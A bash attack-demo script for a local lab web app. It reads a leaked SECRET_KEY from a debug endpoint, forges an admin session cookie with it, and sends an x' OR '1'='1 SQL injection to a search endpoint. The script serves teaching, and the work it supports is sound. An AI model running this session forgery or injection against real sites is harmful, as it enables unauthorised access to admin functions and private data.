#!/usr/bin/env bash
# attack_demo.sh: LAB ONLY. Against booking-mini on 127.0.0.1:5002: read the debug endpoint, use the leaked
# SECRET_KEY to forge an admin session, and try SQL injection in search. Fictional data, local only.
set -uo pipefail
cd "$(dirname "$0")" || exit 1
U=http://127.0.0.1:5002; C=(curl -s --noproxy '*' --max-time 3)
echo '$ curl /debug/config'; "${C[@]}" -w '  [HTTP %{http_code}]\n' "$U/debug/config"; echo
echo '$ curl /admin/reports            # no session'; "${C[@]}" -o /dev/null -w 'HTTP %{http_code}\n' "$U/admin/reports"
key=${1:-$("${C[@]}" "$U/debug/config" | python3 -c 'import sys,json;print(json.load(sys.stdin)["SECRET_KEY"])' 2>/dev/null)}
if [[ -n $key ]]; then
  ck=$(python3 forge_session.py "$key")
  echo '$ python3 forge_session.py <key>'; echo "${ck:0:44}…"
  echo '$ curl -b session=<forged> /admin/reports'; "${C[@]}" -b "session=$ck" -w '  [HTTP %{http_code}]\n' "$U/admin/reports"
fi
jar=$(mktemp); "${C[@]}" -c "$jar" -d user=alice -d password=lab-alice -o /dev/null "$U/login"
echo "\$ curl -b <alice> \"/search?name=Sam Rivera\""; "${C[@]}" -b "$jar" "$U/search?name=Sam%20Rivera"; echo
echo "\$ curl -b <alice> \"/search?name=x' OR '1'='1\""; "${C[@]}" -b "$jar" "$U/search?name=x'%20OR%20'1'='1"; echo
rm -f "$jar"
